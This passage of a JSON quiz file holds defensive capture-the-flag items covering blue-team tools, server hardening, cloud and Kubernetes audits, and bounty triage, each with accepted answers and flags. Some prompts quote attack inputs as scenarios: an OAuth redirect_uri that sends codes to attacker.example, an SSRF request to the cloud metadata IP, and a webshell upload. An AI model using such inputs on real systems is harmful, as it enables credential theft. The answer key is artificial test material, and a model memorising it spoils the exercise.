      "xp": 500,
      "reqRank": 6,
      "domain": "Malware & MITRE",
      "title": "Malware Pattern Matching Language",
      "prompt": "Threat researchers write portable binary and string signature rules (\"rule Suspicious_ELF { strings: ... condition: ... }\") using what 4-letter open-source engine?",
      "answers": [
        "yara"
      ],
      "hint": "Created by VirusTotal — 4 letters starting with Y.",
      "toolHint": "status",
      "lesson": "YARA lets blue teams scan disks, RAM dumps, and uploads deterministically for specific malware family artifacts."
    },
    {
      "num": 96,
      "id": "CTF-096",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Malware & MITRE",
      "title": "Generic SIEM Detection Format",
      "prompt": "While YARA matches files and Snort/Suricata match packets, what 5-letter YAML open standard writes vendor-neutral SIEM log detection rules?",
      "answers": [
        "sigma"
      ],
      "hint": "Greek letter (5 letters) — compiles to Splunk, Elastic, Sentinel, QRadar.",
      "toolHint": "status",
      "lesson": "Sigma rules allow SOC analysts to share threat-hunting detections across completely different SIEM platforms."
    },
    {
      "num": 97,
      "id": "CTF-097",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Linux & Kernel",
      "title": "In-Kernel Runtime Security Engine",
      "prompt": "Modern Linux EDR and cloud-native firewalls (Falco, Cilium, Tetragon) trace syscalls and drop malicious packets inside the kernel safely using what 4-letter technology?",
      "answers": [
        "ebpf",
        "bpf"
      ],
      "hint": "Extended Berkeley Packet Filter (4 letters).",
      "toolHint": "status",
      "lesson": "eBPF provides near-zero-overhead syscall observability and runtime enforcement without risky kernel modules."
    },
    {
      "num": 98,
      "id": "CTF-098",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Network Forensics",
      "title": "Mutual Certificate Authentication",
      "prompt": "Zero-Trust service meshes require BOTH the server AND the client to present signed X.509 certificates during the TLS handshake. Name this 4-letter protocol shorthand.",
      "answers": [
        "mtls",
        "mutual tls"
      ],
      "hint": "m + TLS.",
      "toolHint": "status",
      "lesson": "mTLS prevents rogue machines on an internal network from even establishing a TCP application session with APIs."
    },
    {
      "num": 99,
      "id": "CTF-099",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Network Forensics",
      "title": "CIDR /27 Incident Containment",
      "prompt": "Critical Containment -> Ransomware beacon originated at 10.99.240.142/27. Use \"cidr 10.99.240.142/27\" and submit the exact LAST usable host IP in that subnet.",
      "answers": [
        "10.99.240.158"
      ],
      "hint": "Run: cidr 10.99.240.142/27 — read \"Usable Range\" end IP!",
      "toolHint": "cidr",
      "lesson": "Fast, exact subnet isolation stops lateral spread during live ransomware response without taking down adjacent systems."
    },
    {
      "num": 100,
      "id": "CTF-100",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "SOC & Crypto",
      "title": "Grandmaster Final — Multi-Stage Boss",
      "prompt": "FINAL BOSS (CTF-100) -> Combine 4 tools on this live artifact! JWT: \"eyJhbGciOiJFZERTQSIsInRpZXIiOiJFTElURSJ9.eyJvcCI6IkNURi0xMDAiLCJwYXlsb2FkIjoiMTIgN2UgNzkgN2UgNjYgNzkgNmEgNzkgNjUgNDcgMWYgNzkgNDkgNjUgNzkgN2QgN2EgNjEgNzkgN2UgNjEgN2QgNDQgN2IgNmQgNjUgMWUgN2QifQ.verified\". Decode JWT -> xor 0x2F <payload> -> rev -> b64dec!",
      "answers": [
        "grandmaster_whitehat",
        "fs{grandmaster_whitehat}"
      ],
      "hint": "Chain: jwtdec <tok> -> xor 0x2F <payload> -> rev <out> -> b64dec <out>",
      "toolHint": "jwtdec",
      "lesson": "Multi-stage cryptographic recovery proves disciplined end-to-end blue-team analytical skill!"
    },
    {
      "num": 101,
      "id": "CTF-101",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Account Defense",
      "title": "Phishing-Resistant Hardware MFA",
      "prompt": "Scammers use AiTM phishing proxies to steal 6-digit SMS and app OTP codes. Which 5-character open authentication standard (used by YubiKey & Passkeys) binds login cryptographically to the real domain?",
      "answers": [
        "fido2",
        "webauthn",
        "passkey",
        "u2f"
      ],
      "hint": "Starts with FIDO... (or WebAuthn).",
      "toolHint": "status",
      "lesson": "FIDO2 / WebAuthn passkeys verify the exact TLS origin domain in hardware, neutralizing phishing proxies completely."
    },
    {
      "num": 102,
      "id": "CTF-102",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Database Defense",
      "title": "Loopback-Only Database Binding",
      "prompt": "You deploy PostgreSQL or Redis for a local web server and must prevent external internet scanners from reaching the DB port. Which exact IPv4 loopback address should you bind it to?",
      "answers": [
        "127.0.0.1",
        "localhost"
      ],
      "hint": "Standard IPv4 loopback address starting with 127.",
      "toolHint": "status",
      "lesson": "Binding databases strictly to 127.0.0.1 or a private WireGuard interface eliminates direct internet DB attacks."
    },
    {
      "num": 103,
      "id": "CTF-103",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Webserver Defense",
      "title": "Disable Nginx Directory Listing",
      "prompt": "Misconfigured webservers expose raw directory listings of /backups/ or /uploads/. Which 9-letter Nginx directive must be set to \"off\" to stop directory browsing?",
      "answers": [
        "autoindex",
        "autoindex off"
      ],
      "hint": "Single word combining auto + index.",
      "toolHint": "status",
      "lesson": "Setting \"autoindex off;\" and \"server_tokens off;\" hides file listings and exact version banners from scanners."
    },
    {
      "num": 104,
      "id": "CTF-104",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Account Defense",
      "title": "SIM-Swap Account Hijack Defense",
      "prompt": "Fraudsters bribe or trick mobile carriers into transferring a victim's phone number to a rogue SIM card to intercept text-message login codes. Name this 2-word attack (___ Swap).",
      "answers": [
        "sim swap",
        "sim-swap",
        "sim swapping",
        "sim jacking"
      ],
      "hint": "Two words: SIM ____.",
      "toolHint": "status",
      "lesson": "Never use SMS as your primary 2FA on email, banking, or social media — switch to TOTP authenticator apps or FIDO2 hardware keys."
    },
    {
      "num": 105,
      "id": "CTF-105",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Backup Defense",
      "title": "Ransomware-Proof 3-2-1 Backup Rule",
      "prompt": "In the classic 3-2-1 backup strategy (3 copies, 2 media types, 1 offsite), what crucial 4th property ensures even a compromised admin account cannot delete or encrypt your offsite backup?",
      "answers": [
        "immutable",
        "air-gapped",
        "offline",
        "immutability",
        "worm"
      ],
      "hint": "Read-only / unchangeable backups (starts with immut... or offline).",
      "toolHint": "status",
      "lesson": "Immutable object-lock or offline air-gapped backups guarantee clean recovery from ransomware without ever paying extortion."
    },
    {
      "num": 106,
      "id": "CTF-106",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Database Defense",
      "title": "PostgreSQL Modern Password Hash",
      "prompt": "In PostgreSQL pg_hba.conf, legacy \"md5\" password auth is deprecated. Which modern salted challenge-response method (scram-___-___) should defenders enforce?",
      "answers": [
        "scram-sha-256",
        "scram-sha256",
        "scram"
      ],
      "hint": "SCRAM paired with SHA-256 (hyphenated).",
      "toolHint": "status",
      "lesson": "Enforcing scram-sha-256 plus hostssl in pg_hba.conf protects database credentials in transit and at rest."
    },
    {
      "num": 107,
      "id": "CTF-107",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Webserver Defense",
      "title": "Nginx Request Rate-Limiting Directive",
      "prompt": "To stop brute-force login floods and Layer-7 scraper abuse at the webserver edge, which Nginx http-block directive defines a shared per-IP rate zone (limit_req_____)?",
      "answers": [
        "limit_req_zone",
        "limit_req"
      ],
      "hint": "limit_req_ + 4-letter word for area.",
      "toolHint": "status",
      "lesson": "Pairing limit_req_zone with burst/nodelay stops automated credential stuffing before requests ever hit your app or database."
    },
    {
      "num": 108,
      "id": "CTF-108",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Account Defense",
      "title": "Rogue Third-Party Social App Cleanup",
      "prompt": "Attackers trick creators into approving malicious \"Analytics Booster\" social media integrations that keep access even after a password change. Which 5-letter authorization protocol tokens must you revoke in Connected Apps?",
      "answers": [
        "oauth",
        "oauth2",
        "oauth 2.0"
      ],
      "hint": "Open Authorization standard (5 letters).",
      "toolHint": "status",
      "lesson": "After any suspected account compromise, change passwords, log out all sessions, AND revoke every suspicious OAuth connected app!"
    },
    {
      "num": 109,
      "id": "CTF-109",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Anti-Scam Defense",
      "title": "Business Email Compromise Acronym",
      "prompt": "Scammers spoof a CEO or vendor email requesting an urgent bank wire change. Name this 3-letter financial cybercrime category (mitigated via out-of-band phone callback verification).",
      "answers": [
        "bec",
        "business email compromise"
      ],
      "hint": "3-letter acronym: Business Email Compromise.",
      "toolHint": "status",
      "lesson": "Never authorize wire transfers or gift-card purchases from email alone — always verify on a previously known phone number."
    },
    {
      "num": 110,
      "id": "CTF-110",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Blue Team Tools",
      "title": "Open-Source Linux Security Auditor",
      "prompt": "Which popular 5-letter open-source Linux auditing CLI tool (\"sudo <tool> audit system\") scans Debian/Ubuntu servers for weak SSH configs, missing firewalls, kernel settings, and gives a hardening score?",
      "answers": [
        "lynis"
      ],
      "hint": "5-letter security auditing tool by CISOfy starting with Ly...",
      "toolHint": "status",
      "lesson": "Running \"sudo lynis audit system\" quarterly gives solo defenders and blue teams an instant prioritized hardening checklist."
    },
    {
      "num": 111,
      "id": "CTF-111",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Webserver Defense",
      "title": "Stop Webshell Execution in Uploads",
      "prompt": "A classic website compromise lets an attacker upload evil.php into /var/www/uploads/ and visit it to gain RCE. Besides validating magic bytes, what must your webserver block inside /uploads/? (Two words: script _____ or PHP execution).",
      "answers": [
        "script execution",
        "php execution",
        "code execution",
        "execution"
      ],
      "hint": "Never allow the webserver to execute uploaded files (______ execution).",
      "toolHint": "status",
      "lesson": "Store user uploads outside webroot or serve /uploads/ strictly as static downloads with execution disabled and random filenames."
    },
    {
      "num": 112,
      "id": "CTF-112",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Database Defense",
      "title": "Redis Authentication Directive",
      "prompt": "Unauthenticated Redis instances exposed on TCP/6379 are hijacked within minutes by cryptominers and SSH-key writers. Which 11-letter redis.conf directive enforces password authentication (and pairs with ACLs)?",
      "answers": [
        "requirepass",
        "acl"
      ],
      "hint": "Combines require + pass.",
      "toolHint": "status",
      "lesson": "Always bind Redis to 127.0.0.1, enable ACL/requirepass, and rename or disable dangerous commands like FLUSHALL and CONFIG."
    },
    {
      "num": 113,
      "id": "CTF-113",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Account Defense",
      "title": "Infostealer Session Hijack Response",
      "prompt": "A creator ran a trojanized \"sponsor PDF/EXE\" that stole browser cookies, bypassing 2FA on YouTube/X/Facebook. Changing the password alone sometimes fails — what active browser artifacts must be revoked immediately?",
      "answers": [
        "sessions",
        "session cookies",
        "cookies",
        "tokens",
        "active sessions"
      ],
      "hint": "Sign out all active ________ / revoke stolen ________.",
      "toolHint": "status",
      "lesson": "Infostealers hijack live session cookies; immediately clean/reinstall the infected OS, then use \"Sign out of all devices\" + rotate passwords from a clean device!"
    },
    {
      "num": 114,
      "id": "CTF-114",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Blue Team Tools",
      "title": "Open-Source SIEM & Host EDR Platform",
      "prompt": "Which 5-letter open-source XDR/SIEM platform (agent + manager + dashboard) provides free real-time File Integrity Monitoring (FIM), vulnerability detection, and log alerting for blue teams?",
      "answers": [
        "wazuh"
      ],
      "hint": "5-letter open-source SIEM/FIM tool starting with W.",
      "toolHint": "status",
      "lesson": "Wazuh deploys lightweight agents across Linux and Windows hosts so even small companies get enterprise-grade FIM and intrusion alerting for free."
    },
    {
      "num": 115,
      "id": "CTF-115",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Blue Team Tools",
      "title": "High-Speed Network IDS/IPS Engine",
      "prompt": "Which 8-letter multi-threaded open-source Network IDS/IPS engine inspects live PCAP/interface traffic against Emerging Threats rules to alert or drop malicious payloads in real time?",
      "answers": [
        "suricata",
        "snort"
      ],
      "hint": "8-letter IDS named after the meerkat species.",
      "toolHint": "status",
      "lesson": "Pairing Suricata network inspection with host-level auditd/Wazuh gives defenders full visibility from wire to syscall."
    },
    {
      "num": 116,
      "id": "CTF-116",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Database Defense",
      "title": "Defense-in-Depth Data-at-Rest Protection",
      "prompt": "If an attacker steals a raw cloud volume snapshot or physical backup drive, what 3-letter database/storage encryption capability (Transparent Data Encryption) keeps raw disk pages unreadable without the separate KMS key?",
      "answers": [
        "tde",
        "kms",
        "transparent data encryption",
        "luks"
      ],
      "hint": "3-letter acronym: Transparent Data Encryption (or LUKS/KMS).",
      "toolHint": "status",
      "lesson": "Always separate encryption keys (managed via KMS/HSM) from encrypted database backups so stolen storage files remain mathematically useless."
    },
    {
      "num": 117,
      "id": "CTF-117",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Webserver Defense",
      "title": "Authenticated Origin Pulls Defense",
      "prompt": "Attackers discover your real origin server IP via historical DNS records and send DDoS/WAF-bypass traffic directly to your VPS, skipping Cloudflare. Which Cloudflare TLS feature makes your origin reject any request not signed by Cloudflare's client certificate?",
      "answers": [
        "authenticated origin pulls",
        "origin pulls",
        "mtls",
        "aop"
      ],
      "hint": "Authenticated ______ Pulls (or mTLS).",
      "toolHint": "status",
      "lesson": "Combine Authenticated Origin Pulls + firewalling TCP/443 strictly to Cloudflare IP ranges so origin-bypass attacks hit a brick wall."
    },
    {
      "num": 118,
      "id": "CTF-118",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Architecture Defense",
      "title": "Eliminating Standing Admin Privileges",
      "prompt": "Instead of leaving root or Cloud Admin roles assigned 24/7 (where one stolen laptop compromises everything), mature security teams grant temporary elevated roles only during approved windows. Name this 3-letter model (___ Access).",
      "answers": [
        "jit",
        "just-in-time",
        "just in time",
        "zsp"
      ],
      "hint": "Just-In-Time (3 letters).",
      "toolHint": "status",
      "lesson": "Just-In-Time (JIT) elevation shrinks the window of administrative exposure from 365 days/year down to minutes."
    },
    {
      "num": 119,
      "id": "CTF-119",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Future Tech Defense",
      "title": "Memory-Safe Systems Programming Language",
      "prompt": "CISA and NSA urge teams building new security-critical parsers, proxies, and system tools to eliminate buffer overflows and use-after-free bugs at compile time using which 4-letter memory-safe language?",
      "answers": [
        "rust"
      ],
      "hint": "4-letter systems language famous for its borrow checker.",
      "toolHint": "status",
      "lesson": "Memory-safety vulnerabilities cause ~70% of historical high-severity CVEs — adopting Rust and WebAssembly sandboxes kills entire bug classes by design."
    },
    {
      "num": 120,
      "id": "CTF-120",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Blue Team Ops",
      "title": "Incident Response 6-Phase Standard",
      "prompt": "In NIST SP 800-61 incident response (Preparation -> Detection & Analysis -> Containment, Eradication & Recovery -> Post-Incident Activity), which critical phase stops active bleeding BEFORE you wipe/eradicate or recover systems?",
      "answers": [
        "containment"
      ],
      "hint": "11-letter phase isolating affected hosts before eradication.",
      "toolHint": "status",
      "lesson": "Immediate containment preserves forensic evidence while halting lateral movement before clean eradication and recovery."
    },
    {
      "num": 121,
      "id": "CTF-121",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Cyber Range // lab-vault-01",
      "title": "Box #1 Stage 1: Service & Path Enumeration",
      "prompt": "Cyber-Range Target [lab-vault-01.fs.local]: Run \"scan lab-vault-01\" to enumerate open services and uncover the hidden backup directory accidentally listed in robots.txt. Submit the disallowed backup filename.",
      "answers": [
        "lab_vault_env.bak",
        "/backup/lab_vault_env.bak"
      ],
      "hint": "Run: scan lab-vault-01 — check the robots.txt disallow entry.",
      "toolHint": "scan",
      "lesson": "Never list sensitive backup paths in robots.txt; attackers read robots.txt first during passive reconnaissance."
    },
    {
      "num": 122,
      "id": "CTF-122",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Cyber Range // lab-vault-01",
      "title": "Box #1 Stage 2: Leaked Backup Artifact Extraction",
      "prompt": "Cyber-Range Target [lab-vault-01.fs.local]: Inspect the exposed backup file using \"cat lab_vault_env.bak\" and decode the Base64 token \"RlN7VkFVTFRfRk9PVEhPTERfMDF9\" to capture the user flag.",
      "answers": [
        "fs{vault_foothold_01}",
        "vault_foothold_01"
      ],
      "hint": "Run: cat lab_vault_env.bak -> b64dec <token>",
      "toolHint": "b64dec",
      "lesson": "Backup files (.bak, .old, .swp) left inside webroots bypass server-side execution and download raw secrets as plain text."
    },
    {
      "num": 123,
      "id": "CTF-123",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Cyber Range // lab-vault-01",
      "title": "Box #1 Stage 3: Secret File Permission Remediation",
      "prompt": "Cyber-Range Target [lab-vault-01.fs.local]: Remediation Audit — Before sealing this box, what strict 3-digit Linux chmod mode locks an application .env file so ONLY the service owner can read it (r--------)?",
      "answers": [
        "400",
        "0400"
      ],
      "hint": "Test with built-in tool: chmod 400 (read-only for owner).",
      "toolHint": "chmod",
      "lesson": "Moving secrets outside the webroot and enforcing chmod 400/600 prevents accidental disclosure and non-owner reads."
    },
    {
      "num": 124,
      "id": "CTF-124",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Cyber Range // lab-api-02",
      "title": "Box #2 Stage 1: Exposed API Schema Recon",
      "prompt": "Cyber-Range Target [lab-api-02.fs.local]: Run \"scan lab-api-02\" and inspect \"cat lab_api_swagger.json\". Which unauthenticated internal endpoint exposes billing invoice records?",
      "answers": [
        "/api/v1/internal/invoices",
        "api/v1/internal/invoices"
      ],
      "hint": "Run: scan lab-api-02 -> cat lab_api_swagger.json",
      "toolHint": "scan",
      "lesson": "Disable public Swagger/OpenAPI docs in production or put them behind authenticated internal VPN access."
    },
    {
      "num": 125,
      "id": "CTF-125",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Cyber Range // lab-api-02",
      "title": "Box #2 Stage 2: BOLA / IDOR Trace Analysis",
      "prompt": "Cyber-Range Target [lab-api-02.fs.local]: Inspect \"cat lab_api_trace.http\" — a user with ID 1042 queried invoice #1001 and received hex-tagged response \"46537b4150495f424f4c415f504154434845447d\". Decode the hex flag.",
      "answers": [
        "fs{api_bola_patched}",
        "api_bola_patched"
      ],
      "hint": "Run: cat lab_api_trace.http -> hex2txt <hex>",
      "toolHint": "hex2txt",
      "lesson": "Broken Object Level Authorization (OWASP API1) is stopped by enforcing server-side ownership checks (WHERE id=? AND owner_id=session.uid)."
    },
    {
      "num": 126,
      "id": "CTF-126",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Cyber Range // lab-api-02",
      "title": "Box #2 Stage 3: JWT Audience Claim Pinning",
      "prompt": "Cyber-Range Target [lab-api-02.fs.local]: Remediation — Which standard 3-letter JWT claim must an API microservice verify alongside signature & exp so tokens issued for a different app cannot be replayed against billing?",
      "answers": [
        "aud",
        "audience"
      ],
      "hint": "3-letter RFC 7519 claim standing for Audience.",
      "toolHint": "jwtdec",
      "lesson": "Always validate iss, aud, exp, and pinned algorithms (RS256/EdDSA) to prevent cross-service JWT token confusion."
    },
    {
      "num": 127,
      "id": "CTF-127",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Cyber Range // lab-cloud-03",
      "title": "Box #3 Stage 1: Cloud IAM Over-Permission Audit",
      "prompt": "Cyber-Range Target [lab-cloud-03.fs.local]: Run \"scan lab-cloud-03\" and inspect \"cat lab_cloud_iam.json\". Which overly permissive wildcard action + resource pattern grants full bucket exfiltration risk?",
      "answers": [
        "s3:*",
        "s3:getobject",
        "*"
      ],
      "hint": "Run: cat lab_cloud_iam.json and inspect the Action field.",
      "toolHint": "cat",
      "lesson": "Replace wildcard IAM permissions like s3:* on Resource:* with explicit least-privilege bucket/prefix ARNs."
    },
    {
      "num": 128,
      "id": "CTF-128",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Cyber Range // lab-cloud-03",
      "title": "Box #3 Stage 2: Cloud Metadata SSRF Hardening",
      "prompt": "Cyber-Range Target [lab-cloud-03.fs.local]: An SSRF flaw tries to fetch 169.254.169.254/latest/meta-data/ without custom headers. Enforcing which AWS Instance Metadata Service version requires a session PUT token and blocks simple GET SSRF?",
      "answers": [
        "imdsv2",
        "v2"
      ],
      "hint": "6-character name: IMDS + version 2.",
      "toolHint": "status",
      "lesson": "Enforcing IMDSv2 (HttpTokens=required) with hop-limit=1 eliminates classic single-GET SSRF credential theft in cloud VMs."
    },
    {
      "num": 129,
      "id": "CTF-129",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Cyber Range // lab-cloud-03",
      "title": "Box #3 Stage 3: XOR Cloud Keystream Extraction",
      "prompt": "Cyber-Range Target [lab-cloud-03.fs.local]: Recovered obfuscated IAM recovery token XORed with single byte 0x3C -> \"7a 6f 47 7f 70 73 69 78 63 66 79 6e 73 63 68 6e 69 6f 68 41\". Decrypt using built-in \"xor\" tool.",
      "answers": [
        "fs{cloud_zero_trust}",
        "cloud_zero_trust"
      ],
      "hint": "Run: xor 0x3c <hex bytes>",
      "toolHint": "xor",
      "lesson": "Single-byte XOR is trivially reversible; store cloud recovery secrets inside hardware-backed KMS/HSM envelopes only."
    },
    {
      "num": 130,
      "id": "CTF-130",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Cyber Range // lab-k8s-04",
      "title": "Box #4 Stage 1: Container Escape Manifest Audit",
      "prompt": "Cyber-Range Target [lab-k8s-04.fs.local]: Run \"scan lab-k8s-04\" and read \"cat lab_k8s_pod.yaml\". Which boolean securityContext field allows the container full root capabilities and host device access?",
      "answers": [
        "privileged",
        "privileged: true"
      ],
      "hint": "Run: cat lab_k8s_pod.yaml and look under securityContext.",
      "toolHint": "cat",
      "lesson": "Running Kubernetes pods with privileged:true allows trivial container-to-node escapes; enforce Pod Security Standards (Restricted)."
    },
    {
      "num": 131,
      "id": "CTF-131",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Cyber Range // lab-k8s-04",
      "title": "Box #4 Stage 2: Host Filesystem Volume Exposure",
      "prompt": "Cyber-Range Target [lab-k8s-04.fs.local]: Inside \"lab_k8s_pod.yaml\", which Kubernetes volume type mounts the underlying worker node's root filesystem (\"/\") directly into the container?",
      "answers": [
        "hostpath",
        "hostpath:"
      ],
      "hint": "8-letter camelCase Kubernetes volume key (host____).",
      "toolHint": "cat",
      "lesson": "Block hostPath mounts via OPA Gatekeeper / Kyverno admission policies so compromised pods cannot read node /etc or kubelet keys."
    },
    {
      "num": 132,
      "id": "CTF-132",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Cyber Range // lab-k8s-04",
      "title": "Box #4 Stage 3: Immutable Container Rootfs Flag",
      "prompt": "Cyber-Range Target [lab-k8s-04.fs.local]: Which Kubernetes securityContext boolean prevents attackers from dropping webshells or modifying binaries inside a running container filesystem?",
      "answers": [
        "readonlyrootfilesystem",
        "readonlyrootfilesystem: true"
      ],
      "hint": "CamelCase flag combining readOnly + Root + Filesystem.",
      "toolHint": "status",
      "lesson": "Setting readOnlyRootFilesystem:true + allowPrivilegeEscalation:false + runAsNonRoot:true breaks most post-exploitation droppers."
    },
    {
      "num": 133,
      "id": "CTF-133",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Cyber Range // lab-soc-05",
      "title": "Box #5 Stage 1: EDR Living-off-the-Land Hunt",
      "prompt": "Cyber-Range Target [lab-soc-05.fs.local]: Run \"scan lab-soc-05\" and inspect \"cat lab_soc_edr.log\". Which native Windows binary abused to download a remote payload represents a classic LOLBin alert?",
      "answers": [
        "certutil",
        "certutil.exe"
      ],
      "hint": "Run: cat lab_soc_edr.log — check the suspicious parent-child process.",
      "toolHint": "cat",
      "lesson": "Monitoring LOLBins (certutil, bitsadmin, mshta, curl/wget spawned by web workers) catches fileless staging before encryption begins."
    },
    {
      "num": 134,
      "id": "CTF-134",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Cyber Range // lab-soc-05",
      "title": "Box #5 Stage 2: Multi-Layer Exfil Artifact Unwrap",
      "prompt": "Cyber-Range Target [lab-soc-05.fs.local]: The EDR log captured a reversed Base64-in-Hex exfil beacon: \"3d3048564f564653666856525146305844393055374e6c52\". Chain hex2txt -> rev -> b64dec to extract the flag!",
      "answers": [
        "fs{soc_apex_hunt}",
        "soc_apex_hunt"
      ],
      "hint": "Chain 3 built-in tools: hex2txt <hex> -> rev <out> -> b64dec <out>",
      "toolHint": "hex2txt",
      "lesson": "Real adversaries layer trivial encodings to evade regex SIEM alerts; analysts chain CLI transforms cleanly without leaking data to external sites."
    },
    {
      "num": 135,
      "id": "CTF-135",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Cyber Range // lab-soc-05",
      "title": "Box #5 Stage 3: Active Lateral Movement Containment",
      "prompt": "Cyber-Range Target [lab-soc-05.fs.local]: After confirming host compromise via EDR telemetry, what immediate network-level action isolates the infected endpoint while keeping the EDR management channel alive for forensic triage?",
      "answers": [
        "host isolation",
        "network isolation",
        "edr isolation",
        "quarantine",
        "isolate"
      ],
      "hint": "Two words: Host _________ (or quarantine).",
      "toolHint": "status",
      "lesson": "EDR host isolation cuts attacker C2 and lateral SMB/SSH spread instantly without rebooting volatile RAM evidence."
    },
    {
      "num": 136,
      "id": "CTF-136",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #01: Recognizing IDOR vs Intended Access",
      "prompt": "Bounty Report #B-01: A researcher changes \"/profile?user=500\" to \"/profile?user=501\" and views another customer's private tax ID & address without authorization. What 4-letter vulnerability acronym classifies this report?",
      "answers": [
        "idor",
        "bola"
      ],
      "hint": "Insecure Direct Object Reference (4 letters, or OWASP BOLA).",
      "toolHint": "bounties",
      "lesson": "Always verify object ownership server-side from the authenticated session token, never trusting client-supplied IDs."
    },
    {
      "num": 137,
      "id": "CTF-137",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #02: OAuth Open Redirect Token Theft",
      "prompt": "Bounty Report #B-02: An OAuth login flow accepts any domain in \"?redirect_uri=https://attacker.example\" and sends the authorization code there. What strict allowlist control fixes this flaw?",
      "answers": [
        "exact match",
        "allowlist",
        "whitelist",
        "strict allowlist",
        "exact redirect_uri"
      ],
      "hint": "Enforce an _____ match allowlist of registered callback URIs.",
      "toolHint": "bounties",
      "lesson": "OAuth providers must enforce exact string matching on registered redirect_uri values and require PKCE (S256)."
    },
    {
      "num": 138,
      "id": "CTF-138",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #03: Dangling CNAME Subdomain Takeover",
      "prompt": "Bounty Report #B-03: \"promo.company.example\" has a DNS CNAME pointing to a deleted cloud hosting app, letting anyone claim that cloud app and serve phishing under company.example. Name this 2-word vulnerability.",
      "answers": [
        "subdomain takeover"
      ],
      "hint": "Two words: Subdomain ________.",
      "toolHint": "bounties",
      "lesson": "Always remove DNS CNAME/A records BEFORE decommissioning external SaaS, GitHub Pages, or cloud storage buckets."
    },
    {
      "num": 139,
      "id": "CTF-139",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #04: GraphQL Schema Exposure Triage",
      "prompt": "Bounty Report #B-04: Sending \"{ __schema { types { name } } }\" to /graphql in production dumps every internal mutation and hidden admin query. What GraphQL feature must be disabled in production?",
      "answers": [
        "introspection",
        "graphql introspection"
      ],
      "hint": "13-letter GraphQL schema discovery feature.",
      "toolHint": "bounties",
      "lesson": "Disable GraphQL introspection, enforce query depth/cost limits, and apply field-level authorization resolvers."
    },
    {
      "num": 140,
      "id": "CTF-140",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #05: Client-Side JS Secret Exposure",
